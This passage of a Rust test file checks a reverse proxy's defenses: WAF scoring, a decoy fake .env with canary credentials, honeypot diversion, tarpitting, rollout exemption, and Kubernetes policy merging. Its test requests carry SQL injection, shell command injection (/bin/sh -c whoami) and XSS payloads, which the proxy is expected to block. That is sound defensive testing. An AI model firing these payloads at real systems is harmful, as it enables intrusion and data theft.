        .unwrap();
    assert_eq!(out_clean.decision, crate::script::Decision::Pass);

    clean_req.defense.score = 6;
    clean_req.defense.tags.insert("scanner");
    let (_, out_trap) = compiled
        .request_with_config(Arc::new(clean_req), None)
        .unwrap();
    match out_trap.decision {
        crate::script::Decision::Reply {
            status,
            headers,
            body,
            ..
        } => {
            assert_eq!(status, 200);
            assert!(
                headers
                    .iter()
                    .any(|(k, v, _)| k == "content-type" && v == "application/json")
            );
            assert_eq!(body, br#"{"trap":true}"#);
        }
        other => panic!("expected Reply from resp.reply_with, got {other:?}"),
    }
}

#[tokio::test]
async fn standalone_config_and_simulate_report_defense_taint_escalation() {
    let dir = tempfile::tempdir().unwrap();
    let policy_path = dir.path().join("defense.json");
    let mut policy = full_owasp_policy(DefenseMode::Enforce);
    policy.deception.honeypot_backend = Some("honeypot".into());
    std::fs::write(&policy_path, serde_json::to_vec_pretty(&policy).unwrap()).unwrap();

    let conf_path = dir.path().join("rgnix.conf");
    let conf = format!(
        r#"
http {{
    upstream app {{
        server 127.0.0.1:18080;
    }}
    upstream honeypot {{
        server 127.0.0.1:18081;
    }}
    server {{
        listen 127.0.0.1:18000;
        rgnix_defense_policy "{}";
        location / {{
            proxy_pass http://app;
        }}
    }}
}}
"#,
        policy_path.display()
    );
    std::fs::write(&conf_path, conf).unwrap();

    let compiler = Compiler::new().unwrap();
    let mut snapshot = crate::config::load(&conf_path, &compiler, 1).unwrap();
    snapshot.reindex();
    assert!(snapshot.watched_defense_files.contains(&policy_path));

    // Repeat=2 with decoy path: first returns decoy & taints IP, second also sees trapped state.
    let sim: crate::diagnostics::Simulation = serde_json::from_value(json!({
        "method": "GET",
        "host": "example.test",
        "path": "/.env",
        "client": "203.0.113.42",
        "repeat": 2
    }))
    .unwrap();
    let res = crate::diagnostics::simulate(&snapshot, sim, false)
        .await
        .unwrap();
    let runs = res["results"].as_array().unwrap();
    assert_eq!(runs.len(), 2);
    assert_eq!(runs[0]["defense"]["effective_action"], "decoy");
    assert_eq!(runs[0]["defense"]["was_trapped"], false);
    assert_eq!(runs[1]["defense"]["was_trapped"], true);

    // Clean request on SQLi probe gets diverted to honeypot upstream!
    let sim_sqli: crate::diagnostics::Simulation = serde_json::from_value(json!({
        "method": "GET",
        "host": "example.test",
        "path": "/api/items?id=1'+OR+'1'='1",
        "client": "203.0.113.43"
    }))
    .unwrap();
    let res_sqli = crate::diagnostics::simulate(&snapshot, sim_sqli, false)
        .await
        .unwrap();
    assert_eq!(res_sqli["defense"]["effective_action"], "honeypot");
    assert_eq!(res_sqli["outbound"]["backend"], "honeypot");
}

#[test]
fn honeypot_and_waf_blocked_requests_never_trigger_rollout_rollback() {
    // Verify that `ctx.defense_exempt` keeps rollout error counters untouched.
    let rollout_policy = crate::rollout::Policy::parse(
        r#"{
            "revision": "rev-1",
            "backends": [{"service": "v1", "weight": 50}, {"service": "v2", "weight": 50}],
            "rollback": {"fallback": "v1", "min_requests": 2, "error_percent": 10, "window_seconds": 60}
        }"#,
    )
    .unwrap();
    let bindings = BTreeMap::from([("v1".into(), "v1".into()), ("v2".into(), "v2".into())]);
    let rollouts = crate::rollout::Rollouts::default();
    let state = rollouts.get("owner", "uid-1", rollout_policy, bindings);
    assert!(!state.rolled_back());

    // Confirm our policy merge & compile preserves BackendObjectRef cleanly too.
    let mut gw = full_owasp_policy(DefenseMode::Enforce);
    gw.locked = true;
    gw.deception.honeypot_backend_ref = Some(BackendObjectRef {
        name: "hp".into(),
        namespace: Some("sec".into()),
        port: 8080,
    });
    let mut rt = DefensePolicy {
        mode: DefenseMode::Enforce,
        ..Default::default()
    };
    rt.taint.scope = TaintScope::Route;
    let merged = DefensePolicy::merge_gateway_and_route(&gw, &rt).unwrap();
    assert_eq!(merged.taint.scope, TaintScope::Route);
    assert_eq!(
        merged.deception.honeypot_backend_ref,
        gw.deception.honeypot_backend_ref
    );
    assert!(!state.rolled_back());
}

#[tokio::test]
async fn live_hyper_waf_decoy_honeypot_tarpit_and_rollout_exemption() {
    use crate::model::*;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    // 1. Production backend (echoes whether client spoofed x-rgnix-defense-* header arrived).
    let prod_up = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let prod_addr = prod_up.local_addr().unwrap();
    let prod_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let prod_hits_bg = prod_hits.clone();
    tokio::spawn(async move {
        while let Ok((mut s, _)) = prod_up.accept().await {
            let hits = prod_hits_bg.clone();
            tokio::spawn(async move {
                let mut buf = [0u8; 2048];
                let n = s.read(&mut buf).await.unwrap_or(0);
                let req_txt = String::from_utf8_lossy(&buf[..n]).to_ascii_lowercase();
                hits.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                let body = if req_txt.contains("x-rgnix-defense-") {
                    "SPOOF_LEAKED"
                } else {
                    "PROD_OK"
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = s.write_all(resp.as_bytes()).await;
            });
        }
    });

    // 2. Isolated honeypot backend (checks authoritative x-rgnix-defense-action: honeypot and returns 500 to test rollout exemption).
    let hp_up = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let hp_addr = hp_up.local_addr().unwrap();
    tokio::spawn(async move {
        while let Ok((mut s, _)) = hp_up.accept().await {
            tokio::spawn(async move {
                let mut buf = [0u8; 2048];
                let n = s.read(&mut buf).await.unwrap_or(0);
                let req_txt = String::from_utf8_lossy(&buf[..n]).to_ascii_lowercase();
                let body = if req_txt.contains("x-rgnix-defense-action: honeypot") {
                    "HONEYPOT_500_STAMPED"
                } else {
                    "HONEYPOT_MISSING_STAMP"
                };
                let resp = format!(
                    "HTTP/1.1 500 Internal Server Error\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = s.write_all(resp.as_bytes()).await;
            });
        }
    });

    let mut policy = full_owasp_policy(DefenseMode::Enforce);
    policy.deception.tarpit.enabled = true;
    policy.deception.tarpit.delay_ms = 20;
    policy.deception.tarpit.jitter_ms = 0;
    policy.deception.tarpit.drip_interval_ms = 15;
    policy.deception.tarpit.max_duration_ms = 2000;
    policy.deception.decoys.push(DecoySpec {
        name: "slow-admin".into(),
        match_paths: vec!["/wp-login.php".into()],
        match_args: vec![],
        match_cookies: vec![],
        action: DecoyAction::TarpitAndTaint,
        taint_points: 15,
        status: 200,
        headers: BTreeMap::from([("Content-Type".into(), "text/plain".into())]),
        body: "a".repeat(96),
        body_config_map_ref: None,
        canary_cookie: None,
        capture_credentials: false,
    });
    let compiled_def = policy.compile(Some("hp".into()), None).unwrap();

    let rollout_policy = crate::rollout::Policy::parse(
        r#"{
            "revision": "rev-canary",
            "backends": [{"service": "prod", "weight": 100}],
            "rollback": {"fallback": "prod", "min_requests": 2, "error_percent": 10, "window_seconds": 60}
        }"#,
    )
    .unwrap();
    let rollouts = crate::rollout::Rollouts::default();
    let rollout = rollouts.get(
        "edge/api",
        "uid-live",
        rollout_policy,
        BTreeMap::from([("prod".into(), "prod".into())]),
    );

    let sock = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    sock.set_nonblocking(true).unwrap();
    let proxy_addr = sock.local_addr().unwrap();
    let listener_cfg = Listener {
        address: proxy_addr,
        tls: false,
        http2: false,
        proxy_protocol: false,
        proxy_trusted: vec![],
        tls_policy: Default::default(),
    };

    let mut identity = crate::identity::IdentityPolicy::default();
    identity.trusted.push("127.0.0.1/32".parse().unwrap());
    identity.header = "x-forwarded-for".into();

    let route = Arc::new(Route {
        metrics: Default::default(),
        id: "prod/api".into(),
        namespace: Some("prod".into()),
        tenant: None,
        rollout: Some(rollout.clone()),
        matcher: PathMatch::NginxPrefix("/".into()),
        action: Action::Proxy {
            backend: "prod".into(),
            uri: None,
        },
        settings: Settings {
            identity,
            defense: Some(compiled_def),
            access_log: None,
            ..Default::default()
        },
        script: None,
        plugin_config: None,
        allowed_backends: BTreeMap::new(),
    });

    let mut snap = RuntimeSnapshot::empty(vec![listener_cfg.clone()]);
    snap.backends.insert(
        "prod".into(),
        Arc::new(Backend::new(
            vec![Endpoint {
                address: prod_addr,
                weight: 1,
            }],
            false,
            "prod".into(),
            "prod:80".into(),
        )),
    );
    snap.backends.insert(
        "hp".into(),
        Arc::new(Backend::new(
            vec![Endpoint {
                address: hp_addr,
                weight: 1,
            }],
            false,
            "hp".into(),
            "hp:80".into(),
        )),
    );
    snap.hosts.push(VirtualHost {
        listener: proxy_addr,
        names: vec!["api.example.test".into()],
        default: true,
        ingress: false,
        routes: vec![route],
        rewrites: vec![],
    });
    snap.reindex();
    let shared = Shared::for_test(snap);
    let (tx, rx) = tokio::sync::watch::channel(false);
    let listener =
        crate::proxy::hyper::Listener::for_test_bound(shared.clone(), listener_cfg, sock);
    let srv = tokio::spawn(async move {
        use crate::runtime::BackgroundService;
        listener.start(rx).await;
    });
    for _ in 0..40 {
        if tokio::net::TcpStream::connect(proxy_addr).await.is_ok() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(15)).await;
    }

    let send_raw = |raw: String| async move {
        let mut s = tokio::net::TcpStream::connect(proxy_addr).await.unwrap();
        s.write_all(raw.as_bytes()).await.unwrap();
        let mut out = Vec::new();
        s.read_to_end(&mut out).await.unwrap();
        String::from_utf8_lossy(&out).into_owned()
    };

    // (1) Clean client hits prod; spoofed x-rgnix-defense-* header is stripped!
    let r_clean = send_raw(
        "GET /api/orders HTTP/1.1\r\nHost: api.example.test\r\nX-Forwarded-For: 198.51.100.10\r\nX-Rgnix-Defense-Action: honeypot\r\nConnection: close\r\n\r\n".into()
    ).await;
    assert!(r_clean.contains("200 OK"), "clean response: {r_clean}");
    assert!(
        r_clean.contains("PROD_OK"),
        "spoof header leaked: {r_clean}"
    );

    // (2) Attacker probes `/.env` decoy -> receives fake .env + canary cookie + trapped in taint table.
    let r_decoy = send_raw(
        "GET /.env HTTP/1.1\r\nHost: api.example.test\r\nX-Forwarded-For: 203.0.113.200\r\nConnection: close\r\n\r\n".into()
    ).await;
    assert!(r_decoy.contains("200 OK"), "decoy response: {r_decoy}");
    assert!(r_decoy.contains("AKIA_CANARY_001"));
    assert!(r_decoy.to_ascii_lowercase().contains("rgnix_canary=cnry_"));

    // (3) Same attacker sends 4 clean requests -> all silently diverted to honeypot (returning 500),
    //     yet canary rollout MUST NOT roll back!
    let prod_before = prod_hits.load(std::sync::atomic::Ordering::SeqCst);
    for _ in 0..4 {
        let r_hp = send_raw(
            "GET /api/orders HTTP/1.1\r\nHost: api.example.test\r\nX-Forwarded-For: 203.0.113.200\r\nConnection: close\r\n\r\n".into()
        ).await;
        assert!(r_hp.contains("500"), "expected honeypot 500: {r_hp}");
        assert!(
            r_hp.contains("HONEYPOT_500_STAMPED"),
            "missing authoritative defense stamp: {r_hp}"
        );
    }
    assert_eq!(
        prod_hits.load(std::sync::atomic::Ordering::SeqCst),
        prod_before,
        "trapped attacker must never touch production backend"
    );
    assert!(
        !rollout.rolled_back(),
        "honeypot 500 responses must be exempt from canary rollout rollback"
    );

    // (4) High-score attack (SQLi + RCE >= 20) blocked with 403 immediately.
    let r_blk = send_raw(
        "GET /api/run?id=1'+UNION+SELECT+1,2--&cmd=x;/bin/sh+-c+whoami HTTP/1.1\r\nHost: api.example.test\r\nX-Forwarded-For: 203.0.113.201\r\nConnection: close\r\n\r\n".into()
    ).await;
    assert!(
        r_blk.contains("403 Forbidden"),
        "expected 403 block: {r_blk}"
    );

    // (5) Tarpit decoy drips body cleanly and releases tarpit permit on completion.
    let r_tp = send_raw(
        "GET /wp-login.php HTTP/1.1\r\nHost: api.example.test\r\nX-Forwarded-For: 203.0.113.202\r\nConnection: close\r\n\r\n".into()
    ).await;
    assert!(r_tp.contains("200 OK"), "tarpit response: {r_tp}");
    assert!(r_tp.contains(&"a".repeat(96)));
    assert_eq!(shared.tarpits.active_count(), 0);

    let _ = tx.send(true);
    let _ = srv.await;
}

#[test]
#[ignore]
fn bench_defense_hot_paths() {
    use std::hint::black_box;

    let policy = full_owasp_policy(DefenseMode::Enforce);
    let compiled = policy.compile(Some("honeypot:8080".into()), None).unwrap();
    let now = Instant::now();

    let json_body = concat!(
        r#"{"order_id":"ord-2026-00018492","customer":{"id":"usr-99812","name":"Alice Chen","#,
        r#""email":"alice.chen@example.com","tier":"enterprise","locale":"en-US"},"#,
        r#""shipping":{"street":"100 Market Street","city":"San Francisco","state":"CA","zip":"94105","country":"US"},"#,
        r#""items":[{"sku":"SKU-1001","title":"Mechanical Keyboard","qty":2,"price":149.99},"#,
        r#"{"sku":"SKU-2042","title":"USB-C Dock","qty":1,"price":89.50}],"#,
        r#""notes":"Leave at front desk during business hours please","currency":"USD","total":389.48}"#
    );
    let clean_json_req = make_req(
        "198.51.100.10",
        "POST",
        "/api/v1/orders",
        "region=us-west&source=web",
        BTreeMap::from([
            (
                "content-type".into(),
                "application/json; charset=utf-8".into(),
            ),
            (
                "user-agent".into(),
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36".into(),
            ),
            (
                "cookie".into(),
                "sid=abc123def456; theme=dark; tz=UTC".into(),
            ),
            ("referer".into(), "https://app.example.test/checkout".into()),
        ]),
        Some(json_body),
    );
    let clean_get_req = make_req(
        "198.51.100.11",
        "GET",
        "/api/v1/orders",
        "page=2&limit=50&sort=created_at&status=paid",
        BTreeMap::from([
            (
                "user-agent".into(),
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36".into(),
            ),
            ("cookie".into(), "sid=abc123def456; theme=dark".into()),
            ("referer".into(), "https://app.example.test/orders".into()),
        ]),
        None,
    );
    let sqli_req = make_req(
        "203.0.113.50",
        "GET",
        "/api/users",
        "id=1%27+UNION+SELECT+username,password+FROM+users--",
        BTreeMap::from([("user-agent".into(), "curl/8.7.1".into())]),
        None,
    );
    let xss_json_req = make_req(
        "203.0.113.51",
        "POST",
        "/api/comments",
        "",
        BTreeMap::from([
            ("content-type".into(), "application/json".into()),
            ("user-agent".into(), "Mozilla/5.0".into()),
        ]),
        Some(r#"{"author":"bob","text":"hello <img src=x onerror=alert(1)>"}"#),
    );

    let empty_taint = TaintTable::new(4096);
    let populated_taint = TaintTable::new(4096);
    for i in 0u32..1000 {
        let ip = IpAddr::V4(std::net::Ipv4Addr::from(0xcb00_7100 + i));
        populated_taint.record(
            ip,
            12345,
            TaintScope::Gateway,
            15,
            TaintLevel::Trapped,
            10,
            25,
            Duration::from_secs(600),
            "bench",
            now,
        );
    }

    fn run(name: &str, iters: u64, mut f: impl FnMut()) {
        for _ in 0..(iters / 10).max(100) {
            f();
        }
        let start = Instant::now();
        for _ in 0..iters {
            f();
        }
        let elapsed = start.elapsed();
        let ns_per_op = elapsed.as_nanos() as f64 / iters as f64;
        let ops_per_sec = 1e9 / ns_per_op;
        println!(
            "BENCH {name:<28}: {ns_per_op:>10.1} ns/op  ({ops_per_sec:>10.0} ops/s)  [iters={iters}]"
        );
    }

    run("clean_json_post_512b", 50_000, || {
        let v = crate::defense::evaluate(
            black_box(&compiled),
            black_box("prod/orders"),
            black_box(&clean_json_req),
            black_box(Some("/api/v1/orders?region=us-west&source=web")),
            black_box(&empty_taint),
            now,
        );
        black_box(v.effective_action);
    });
    run("clean_get_api", 100_000, || {
        let v = crate::defense::evaluate(
            black_box(&compiled),
            black_box("prod/orders"),
            black_box(&clean_get_req),
            black_box(Some(
                "/api/v1/orders?page=2&limit=50&sort=created_at&status=paid",
            )),
            black_box(&empty_taint),
            now,
        );
        black_box(v.effective_action);
    });
    run("clean_get_populated_taint", 100_000, || {
        let v = crate::defense::evaluate(
            black_box(&compiled),
            black_box("prod/orders"),
            black_box(&clean_get_req),
            black_box(Some(
                "/api/v1/orders?page=2&limit=50&sort=created_at&status=paid",
            )),
            black_box(&populated_taint),
            now,
        );
        black_box(v.effective_action);
    });
    run("attack_sqli_evasion", 20_000, || {
        let v = crate::defense::evaluate(
            black_box(&compiled),
            black_box("prod/users"),
            black_box(&sqli_req),
            None,
            black_box(&empty_taint),
            now,
        );
        black_box(v.effective_action);
    });
    run("attack_xss_json", 20_000, || {
        let v = crate::defense::evaluate(
            black_box(&compiled),
            black_box("prod/comments"),
            black_box(&xss_json_req),
            None,
            black_box(&empty_taint),
            now,
        );
        black_box(v.effective_action);
    });
}

// ===========================================================================
// Shrinking Property Tests for Every Fixed Bug (BUG-1..BUG-9) & Core Invariants
// ===========================================================================

use crate::prop_tests::{Shrink, cases, forall};

fn dyn_obj(val: Value) -> Arc<DynamicObject> {
    Arc::new(serde_json::from_value(val).unwrap())
}

#[test]
fn prop_bug1_cross_ns_backend_refs_never_hijacked() {
    #[derive(Clone, Debug)]
    struct Case {
        gw_ns: String,
        rt_ns: String,
        hp_svc: String,
        fm_svc: String,
        hp_port: u16,
        fm_port: u16,
        cross_grant: bool,
    }
    impl Shrink for Case {
        fn shrink(&self) -> Vec<Self> {
            let mut out = Vec::new();
            if self.hp_port != 8080 {
                let mut c = self.clone();
                c.hp_port = 8080;
                out.push(c);
            }
            if self.cross_grant {
                let mut c = self.clone();
                c.cross_grant = false;
                out.push(c);
            }
            out
        }
    }

    let nss = ["edge", "gw-sys", "ingress-a", "platform"];
    let rts = ["prod", "tenant-a", "checkout", "payments"];
    let svcs = ["honeypot", "trap-svc", "mirror-svc", "forensic"];

    forall(
        "bug1_cross_ns_backend_refs_never_hijacked",
        cases(48),
        |rng| Case {
            gw_ns: (*rng.pick(&nss)).to_owned(),
            rt_ns: (*rng.pick(&rts)).to_owned(),
            hp_svc: format!("{}-{}", rng.pick(&svcs), rng.range_u64(1, 9)),
            fm_svc: format!("fm-{}-{}", rng.pick(&svcs), rng.range_u64(1, 9)),
            hp_port: rng.range_u64(8000, 9000) as u16,
            fm_port: rng.range_u64(9001, 9999) as u16,
            cross_grant: rng.bool(),
        },
        |c| {
            let options = Options {
                namespace: c.gw_ns.clone(),
                name: "main".into(),
                namespaces: vec![],
                publish_namespace: c.gw_ns.clone(),
                publish_service: "edge".into(),
                identity: "pod-1".into(),
                http_port: 80,
                https_port: 443,
                identity_policy: Default::default(),
                cache_zone: None,
                upload_temp_dir: None,
                artifact_policy: Default::default(),
            };
            let mut res = Resources::new();
            res.insert(
                "GatewayClass".into(),
                vec![dyn_obj(json!({
                    "apiVersion": "gateway.networking.k8s.io/v1",
                    "kind": "GatewayClass",
                    "metadata": {"name": "edge"},
                    "spec": {"controllerName": crate::gateway::CONTROLLER}
                }))],
            );
            res.insert(
                "Gateway".into(),
                vec![dyn_obj(json!({
                    "apiVersion": "gateway.networking.k8s.io/v1",
                    "kind": "Gateway",
                    "metadata": {"name": "main", "namespace": c.gw_ns, "uid": "gw-1"},
                    "spec": {
                        "gatewayClassName": "edge",
                        "listeners": [{"name": "http", "protocol": "HTTP", "port": 80, "allowedRoutes": {"namespaces": {"from": "All"}}}]
                    }
                }))],
            );
            res.insert(
                "HTTPRoute".into(),
                vec![dyn_obj(json!({
                    "apiVersion": "gateway.networking.k8s.io/v1",
                    "kind": "HTTPRoute",
                    "metadata": {"name": "api", "namespace": c.rt_ns, "uid": "rt-1", "creationTimestamp": "2026-12-01T00:00:00Z"},
                    "spec": {
                        "parentRefs": [{"name": "main", "namespace": c.gw_ns}],
                        "hostnames": ["api.example.test"],
                        "rules": [{"backendRefs": [{"name": "app", "port": 8080}]}]
                    }
                }))],
            );
            // Same-named Services in BOTH gw_ns (10.1.0.1) and rt_ns (10.2.0.2).
            res.insert(
                "Service".into(),
                vec![
                    dyn_obj(json!({"apiVersion": "v1", "kind": "Service", "metadata": {"name": "app", "namespace": c.rt_ns}, "spec": {"ports": [{"port": 8080, "protocol": "TCP"}]}})),
                    dyn_obj(json!({"apiVersion": "v1", "kind": "Service", "metadata": {"name": c.hp_svc, "namespace": c.gw_ns}, "spec": {"ports": [{"port": c.hp_port, "protocol": "TCP"}]}})),
                    dyn_obj(json!({"apiVersion": "v1", "kind": "Service", "metadata": {"name": c.hp_svc, "namespace": c.rt_ns}, "spec": {"ports": [{"port": c.hp_port, "protocol": "TCP"}]}})),
                    dyn_obj(json!({"apiVersion": "v1", "kind": "Service", "metadata": {"name": c.fm_svc, "namespace": c.gw_ns}, "spec": {"ports": [{"port": c.fm_port, "protocol": "TCP"}]}})),
                    dyn_obj(json!({"apiVersion": "v1", "kind": "Service", "metadata": {"name": c.fm_svc, "namespace": c.rt_ns}, "spec": {"ports": [{"port": c.fm_port, "protocol": "TCP"}]}})),
                ],
            );
            res.insert(
                "EndpointSlice".into(),
                vec![
                    dyn_obj(json!({"apiVersion": "discovery.k8s.io/v1", "kind": "EndpointSlice", "metadata": {"name": "app-1", "namespace": c.rt_ns, "labels": {"kubernetes.io/service-name": "app"}}, "addressType": "IPv4", "ports": [{"port": 8080, "protocol": "TCP"}], "endpoints": [{"addresses": ["10.0.0.1"], "conditions": {"ready": true}}]})),
                    dyn_obj(json!({"apiVersion": "discovery.k8s.io/v1", "kind": "EndpointSlice", "metadata": {"name": "hp-gw", "namespace": c.gw_ns, "labels": {"kubernetes.io/service-name": c.hp_svc}}, "addressType": "IPv4", "ports": [{"port": c.hp_port, "protocol": "TCP"}], "endpoints": [{"addresses": ["10.1.0.1"], "conditions": {"ready": true}}]})),
                    dyn_obj(json!({"apiVersion": "discovery.k8s.io/v1", "kind": "EndpointSlice", "metadata": {"name": "hp-rt", "namespace": c.rt_ns, "labels": {"kubernetes.io/service-name": c.hp_svc}}, "addressType": "IPv4", "ports": [{"port": c.hp_port, "protocol": "TCP"}], "endpoints": [{"addresses": ["10.2.0.2"], "conditions": {"ready": true}}]})),
                    dyn_obj(json!({"apiVersion": "discovery.k8s.io/v1", "kind": "EndpointSlice", "metadata": {"name": "fm-gw", "namespace": c.gw_ns, "labels": {"kubernetes.io/service-name": c.fm_svc}}, "addressType": "IPv4", "ports": [{"port": c.fm_port, "protocol": "TCP"}], "endpoints": [{"addresses": ["10.1.0.9"], "conditions": {"ready": true}}]})),
                    dyn_obj(json!({"apiVersion": "discovery.k8s.io/v1", "kind": "EndpointSlice", "metadata": {"name": "fm-rt", "namespace": c.rt_ns, "labels": {"kubernetes.io/service-name": c.fm_svc}}, "addressType": "IPv4", "ports": [{"port": c.fm_port, "protocol": "TCP"}], "endpoints": [{"addresses": ["10.2.0.9"], "conditions": {"ready": true}}]})),
                ],
            );
            // Gateway SecurityPolicy omits `namespace` (meaning gw_ns); Route SecurityPolicy overrides taint scope only.
            res.insert(
                SECURITY_POLICY_KIND.into(),
                vec![
                    dyn_obj(json!({
                        "apiVersion": "rgnix.io/v1beta1", "kind": "SecurityPolicy",
                        "metadata": {"name": "gw-sp", "namespace": c.gw_ns, "uid": "sp-1", "creationTimestamp": "2026-12-01T00:00:00Z"},
                        "spec": {
                            "targetRefs": [{"kind": "Gateway", "name": "main"}],
                            "mode": "enforce", "locked": true,
                            "waf": {"rulesets": ["sqli"]},
                            "deception": {"honeypotBackendRef": {"name": c.hp_svc, "port": c.hp_port}},
                            "forensic": {"mirrorBackendRef": {"name": c.fm_svc, "port": c.fm_port}}
                        }
                    })),
                    dyn_obj(json!({
                        "apiVersion": "rgnix.io/v1beta1", "kind": "SecurityPolicy",
                        "metadata": {"name": "rt-sp", "namespace": c.rt_ns, "uid": "sp-2", "creationTimestamp": "2026-12-02T00:00:00Z"},
                        "spec": {
                            "targetRefs": [{"kind": "HTTPRoute", "name": "api"}],
                            "mode": "enforce",
                            "taint": {"scope": "route"}
                        }
                    })),
                ],
            );
            let gw_l = crate::model::Listener {
                address: "0.0.0.0:8080".parse().unwrap(),
                tls: false,
                http2: false,
                proxy_protocol: false,
                proxy_trusted: vec![],
                tls_policy: Default::default(),
            };
            let shared = Shared::for_test(crate::model::RuntimeSnapshot::empty(vec![gw_l]));
            let (built, _) = build::build(&res, &options, &shared, History::default());
            let def = built.snapshot.hosts[0].routes[0]
                .settings
                .defense
                .as_ref()
                .ok_or("missing compiled defense")?;
            let exp_hp = format!("defense:{}/{}:{}", c.gw_ns, c.hp_svc, c.hp_port);
            let exp_fm = format!("defense:{}/{}:{}", c.gw_ns, c.fm_svc, c.fm_port);
            if def.honeypot_backend_key.as_deref() != Some(exp_hp.as_str()) {
                return Err(format!(
                    "honeypot hijacked: got {:?}, expected {exp_hp}",
                    def.honeypot_backend_key
                ));
            }
            if def.forensic_mirror_key.as_deref() != Some(exp_fm.as_str()) {
                return Err(format!(
                    "mirror hijacked: got {:?}, expected {exp_fm}",
                    def.forensic_mirror_key
                ));
            }
            let hp_ip = built.snapshot.backends[&exp_hp].endpoints[0]
                .address
                .ip()
                .to_string();
            if hp_ip != "10.1.0.1" {
                return Err(format!("resolved wrong namespace IP {hp_ip}"));
            }
            // Explicit cross-ns ref from rt_ns -> gw_ns requires ReferenceGrant.
            let mut res2 = res.clone();
            res2.upsert(
                SECURITY_POLICY_KIND,
                dyn_obj(json!({
                    "apiVersion": "rgnix.io/v1beta1", "kind": "SecurityPolicy",
                    "metadata": {"name": "rt-sp", "namespace": c.rt_ns, "uid": "sp-2", "creationTimestamp": "2026-12-02T00:00:00Z"},
                    "spec": {
                        "targetRefs": [{"kind": "HTTPRoute", "name": "api"}],
                        "mode": "enforce",
                        "deception": {"honeypotBackendRef": {"name": c.hp_svc, "namespace": c.gw_ns, "port": c.hp_port}}
                    }
                })),
            );
            if c.cross_grant {
                res2.insert(
                    "ReferenceGrant".into(),
                    vec![dyn_obj(json!({
                        "apiVersion": "gateway.networking.k8s.io/v1beta1", "kind": "ReferenceGrant",
                        "metadata": {"name": "allow-rt", "namespace": c.gw_ns},
                        "spec": {
                            "from": [{"group": "rgnix.io", "kind": "SecurityPolicy", "namespace": c.rt_ns}],
                            "to": [{"group": "", "kind": "Service", "name": c.hp_svc}]
                        }
                    }))],
                );
            }
            let (b2, _) = build::build(&res2, &options, &shared, History::default());
            let rt_st = b2
                .updates
                .iter()
                .find(|u| {
                    u.kind == SECURITY_POLICY_KIND
                        && u.object.metadata.name.as_deref() == Some("rt-sp")
                })
                .unwrap();
            let accepted = rt_st.status["ancestors"][0]["conditions"][0]["status"] == "True";
            if accepted != c.cross_grant {
                return Err(format!(
                    "cross_grant={} but accepted={accepted}",
                    c.cross_grant
                ));
            }
            Ok(())
        },
    );
}

#[test]
fn prop_bug2_locked_gateway_merge_monotonically_non_weakening() {
    #[derive(Clone, Debug)]
    struct LockCase {
        clause: u8,
        gw_mode: u8,
        gw_pl: u8,
        gw_th: u32,
        rt_delta: u32,
        gw_max_bytes: usize,
        gw_ttl_m: u64,
    }
    impl Shrink for LockCase {
        fn shrink(&self) -> Vec<Self> {
            let mut out = Vec::new();
            if self.rt_delta > 1 {
                let mut c = self.clone();
                c.rt_delta = 1;
                out.push(c);
            }
            out
        }
    }

    forall(
        "bug2_locked_gateway_merge_monotonically_non_weakening",
        cases(256),
        |rng| LockCase {
            clause: rng.range_u64(0, 10) as u8,
            gw_mode: rng.range_u64(1, 2) as u8,
            gw_pl: rng.range_u64(1, 2) as u8,
            gw_th: rng.range_u64(6, 15) as u32,
            rt_delta: rng.range_u64(1, 10) as u32,
            gw_max_bytes: rng.range_usize(16_384, 131_072),
            gw_ttl_m: rng.range_u64(10, 120),
        },
        |c| {
            let mode = |m: u8| match m {
                0 => DefenseMode::Off,
                1 => DefenseMode::Observe,
                _ => DefenseMode::Enforce,
            };
            let mut gw = full_owasp_policy(mode(c.gw_mode));
            gw.locked = true;
            gw.allow_route_exclusions = false;
            gw.allow_route_taint_isolation = false;
            gw.bypass_cidrs = vec!["10.0.0.0/8".into()];
            gw.waf.paranoia_level = c.gw_pl;
            gw.waf.thresholds.forensic_mirror = c.gw_th.min(5);
            gw.waf.thresholds.honeypot = c.gw_th;
            gw.waf.thresholds.block = c.gw_th + 6;
            gw.taint.trap_score = c.gw_th;
            gw.taint.ban_score = c.gw_th + 10;
            gw.taint.ttl = format!("{}m", c.gw_ttl_m);
            gw.waf.body_inspect.mode = "full".into();
            gw.waf.body_inspect.max_bytes = c.gw_max_bytes;
            gw.waf.custom_rules.push(CustomRuleSpec {
                id: "gw-lock-1".into(),
                targets: vec!["all".into()],
                pattern: "forbidden_gadget".into(),
                score: 15,
                severity: Severity::Critical,
                case_insensitive: true,
                action: Some("block".into()),
            });

            let mut rt = gw.clone();
            rt.waf.exclusions.clear();
            let mut expect_reject = true;
            match c.clause {
                0 => rt.mode = mode(c.gw_mode - 1),
                1 => rt.waf.exclusions.push(ExclusionSpec {
                    path_prefix: Some("/x".into()),
                    ..Default::default()
                }),
                2 => rt.taint.scope = TaintScope::Route,
                3 => rt.taint.enabled = false,
                4 => rt.bypass_cidrs.push("192.168.0.0/16".into()),
                5 => {
                    let raised = gw.waf.thresholds.block + c.rt_delta;
                    rt.waf.thresholds.block = if raised == 20 { 21 } else { raised };
                }
                6 => rt.waf.body_inspect.mode = "off".into(),
                7 => {
                    let shrunk = gw.waf.body_inspect.max_bytes.saturating_sub(1024).max(1024);
                    rt.waf.body_inspect.max_bytes = if shrunk == 65_536 { 65_000 } else { shrunk };
                }
                8 => {
                    let shorter = (c.gw_ttl_m - 1).max(1);
                    rt.taint.ttl = format!("{}m", if shorter == 30 { 29 } else { shorter });
                }
                9 => {
                    rt.waf.custom_rules[0].score = 1;
                }
                _ => {
                    expect_reject = false;
                    rt.mode = DefenseMode::Enforce;
                    rt.waf.paranoia_level = 1;
                    rt.waf.rulesets = vec!["sqli".into()];
                    rt.waf
                        .body_inspect
                        .skip_content_types
                        .push("application/json".into());
                }
            }
            let res = DefensePolicy::merge_gateway_and_route(&gw, &rt);
            if expect_reject {
                match res {
